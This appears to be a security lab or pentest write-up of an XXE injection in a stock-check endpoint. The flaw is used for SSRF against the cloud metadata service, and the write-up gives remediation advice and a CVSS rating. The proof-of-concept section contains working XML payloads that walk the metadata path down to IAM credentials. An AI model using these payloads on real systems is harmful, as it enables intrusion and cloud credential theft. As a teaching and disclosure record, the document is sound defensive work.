# Title: XML External Entity (XXE) Injection Leading to Server-Side Request Forgery (SSRF)

## Description
The application is vulnerable to XXE injection in the "Check stock" functionality. Because the XML parser resolves external entities using the `SYSTEM` keyword with arbitrary URLs (not just `file://`), an attacker can force the server to issue HTTP requests to internal resources. This is a form of Server-Side Request Forgery (SSRF).

By targeting the cloud metadata endpoint (`http://169.254.169.254/`), an attacker can retrieve sensitive infrastructure data such as IAM security credentials.

## Steps to Exploit
1. Navigate to a product page and click "Check stock".
2. Intercept the `POST /product/stock` request (XML body) in Burp Suite.
3. Define an external entity pointing to the internal metadata endpoint.
4. Reference the entity within the `productId` element and forward the request.
5. Observe the metadata response; iterate down the metadata path to retrieve IAM credentials.

## Proof of Concept

**Initial Payload (enumerate metadata root):**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

**Drill down to IAM credentials:**
```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```
then
```xml
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">
```

Each response reveals the next path segment, and the final request returns the IAM role's secret access credentials in the response body, confirming SSRF via XXE.

![3201](images/3201.png)
![3202](images/3202.png)
![3203](images/3203.png)
![3204](images/3204.png)

## Impact
- Server-Side Request Forgery against internal-only services.
- Disclosure of cloud metadata and IAM/role credentials, enabling cloud account compromise.
- Access to internal APIs, admin interfaces, and network services not exposed externally.
- Potential lateral movement and full infrastructure compromise.
- Severe loss of confidentiality and integrity.

## Mitigation / Remediation
1. Disable external entity and DTD resolution in the XML parser.
2. Use secure parser configurations (disallow DOCTYPE declarations).
3. Restrict outbound network access from application servers (egress filtering).
4. Enforce IMDSv2 (token-based) on cloud metadata services to mitigate SSRF-based credential theft.
5. Prefer JSON over XML where feasible.

## CVSS Score
**CVSS v3.1 Score: 8.6 (High)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — Straightforward crafted XML payloads.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — No user action required.
- **Scope: Changed** — The vulnerable component (web app) is abused to reach and impact a separate component (internal metadata service).
- **Confidentiality Impact: High** — Exposure of IAM credentials and internal resources.
- **Integrity Impact: None** — No direct data modification in this attack.
- **Availability Impact: None** — No service disruption in this attack.
